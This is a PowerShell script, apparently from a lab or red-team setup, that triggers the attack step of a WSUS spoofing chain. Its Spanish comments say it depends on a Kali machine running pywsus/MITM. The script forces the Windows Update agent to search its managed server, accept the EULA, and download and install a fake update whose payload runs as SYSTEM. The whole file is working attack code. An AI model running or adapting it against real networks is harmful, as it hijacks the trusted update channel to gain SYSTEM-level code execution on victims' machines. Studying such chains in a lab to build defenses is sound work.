# ws01-run-attack.ps1 — Fuerza deteccion + descarga + instalacion del update falso.
# En Install() se ejecuta el payload como SYSTEM. PowerShell ELEVADA, tras ws01-setup.ps1
# y con la cadena de Kali levantada (deploy-kali.sh).
$ErrorActionPreference = "Stop"
$session  = New-Object -ComObject Microsoft.Update.Session
$searcher = $session.CreateUpdateSearcher()
$searcher.ServerSelection = 1   # 1 = ssManagedServer -> usa WUServer, NO Microsoft online
$searcher.Online = $true
$result = $searcher.Search("IsInstalled=0")
Write-Host ("Encontrados: {0}" -f $result.Updates.Count)
if ($result.Updates.Count -eq 0) { Write-Warning "No se ofrecio update. Revisa pywsus/MITM."; return }
$coll = New-Object -ComObject Microsoft.Update.UpdateColl
foreach ($u in $result.Updates) { $u.AcceptEula(); [void]$coll.Add($u); Write-Host (" + {0}" -f $u.Title) }
$dl = $session.CreateUpdateDownloader(); $dl.Updates = $coll; [void]$dl.Download()
Write-Host ("Descargado: {0}" -f $coll.Item(0).IsDownloaded)
$inst = $session.CreateUpdateInstaller(); $inst.Updates = $coll
$ir = $inst.Install()
Write-Host ("InstallResult: {0}  HRESULT: 0x{1:X8}" -f $ir.ResultCode, $ir.HResult)
Write-Host "(ResultCode 2 = orcSucceeded = exito). Verifica con ws01-verify.ps1"
